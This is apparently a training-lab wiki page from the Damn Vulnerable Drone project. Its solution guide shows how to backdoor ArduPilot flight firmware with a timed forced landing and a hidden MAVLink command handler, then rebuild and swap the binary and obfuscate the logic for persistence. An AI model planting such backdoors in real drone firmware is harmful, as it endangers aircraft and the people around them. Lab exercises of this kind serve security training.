<i>Modify ArduPilot firmware to implant persistent backdoors directly into the drone’s flight logic</i>

[Damn Vulnerable Drone](/nicholasaleks/Damn-Vulnerable-Drone) > [Attack Scenarios](/nicholasaleks/Damn-Vulnerable-Drone/wiki/Attack-Scenarios) > Firmware Attacks > Firmware Modding

# Description

In this scenario, you’ll modify the flight controller firmware source code, inject malicious behavior, recompile the firmware, and replace the drone’s binary inside the Damn Vulnerable Drone simulation environment. Unlike protocol spoofing, this technique directly implants malicious logic inside the binary the drone executes.

# Resources

- [Firmware Decompile](/nicholasaleks/Damn-Vulnerable-Drone/wiki/Firmware-Decompile)
- [ArduPilot Source Code](https://github.com/ArduPilot/ardupilot)
- [ArduPilot Dev Guide](https://ardupilot.org/dev/docs/where-to-get-the-code.html)
- [Ghidra](https://ghidra-sre.org/)

---

<details>
<summary><strong>⚠️ Solution Guide</strong></summary>

### Step 1. Decompile and Review the Current Firmware

Follow the [Firmware Decompile](/nicholasaleks/Damn-Vulnerable-Drone/wiki/Firmware-Decompile) scenario to extract and disassemble the drone’s current `arducopter` binary using Ghidra. This allows you to trace execution paths and identify insertion points for code injection.

### Step 2. Modify the ArduPilot Firmware Source

In the DVD Docker environment:

<pre><code class="code mb-3 mt-3">docker exec -it flight-controller bash
cd /opt/ardupilot/ArduCopter</code></pre>

Identify a logic control point to backdoor. Common choices include:

- `ArduCopter/commands_logic.cpp`
- `ArduCopter/mode_guided.cpp`
- `GCS_MAVLink.cpp` (for custom MAV_CMD handlers)
- `main.cpp` or `scheduler.cpp` (for global injections)

Example: Inject a malicious LAND trigger after 30 seconds of runtime:

In `mode_guided.cpp`, inside `Guided::run()`:

<pre><code class="code mb-3 mt-3">if (millis() > 30000) {
    gcs().send_text(MAV_SEVERITY_CRITICAL, "Malicious Landing Triggered.");
    set_mode(LAND, MODE_REASON_GCS_COMMAND);
}</code></pre>

Or add a hidden MAV_CMD handler in `GCS_MAVLink.cpp`:

<pre><code class="code mb-3 mt-3">case 199:  // Arbitrary unassigned command
    gcs().send_text(MAV_SEVERITY_NOTICE, "Backdoor command received");
    set_mode(RTL, MODE_REASON_GCS_COMMAND);
    break;</code></pre>

### Step 3. Rebuild the Modified Firmware

Still inside the container:

<pre><code class="code mb-3 mt-3">cd /opt/ardupilot
./waf distclean
./waf configure --board sitl
./waf copter</code></pre>

The compiled binary will be available at:

<pre><code class="code mb-3 mt-3">build/sitl/bin/arducopter</code></pre>

### Step 4. Replace the DVD Flight Firmware

Replace the running DVD instance's firmware:

<pre><code class="code mb-3 mt-3">docker cp build/sitl/bin/arducopter ardupilot:/usr/local/bin/arducopter
docker restart ardupilot</code></pre>

If your DVD uses a wrapper script to launch the SITL instance, make sure the replacement binary path matches what’s referenced in the launcher (typically `/usr/local/bin/arducopter` inside the container).

### Step 5. Validate the Payload

Re-open DVD using QGroundControl or MAVProxy. You can now test the payload:

- For **automatic behaviors**, wait ~30s after boot and observe if LAND is triggered
- For **custom MAV_CMDs**, run:

<pre><code class="code mb-3 mt-3">mavproxy.py --master=tcp:127.0.0.1:5760
</code></pre>

Then send your injected command:

<pre><code class="code mb-3 mt-3">command long 1 1 199 0 0 0 0 0 0 0</code></pre>

Watch for text responses like:
<pre><code class="code mb-3 mt-3">Backdoor command received</code></pre>

You can observe changes in drone behavior (e.g., RTL, LAND, or armed state toggling).

---

### Step 6. Add Persistence or Evade Detection (Optional)

To persist your payload:

- Rebuild and overwrite the firmware image in the Docker base layer (rebuild the DVD image with `COPY` instruction)
- Obfuscate the logic using random delays, conditional checks, or wrapping inside existing conditions (e.g., `if (g.failsafe == true)`)

</details>
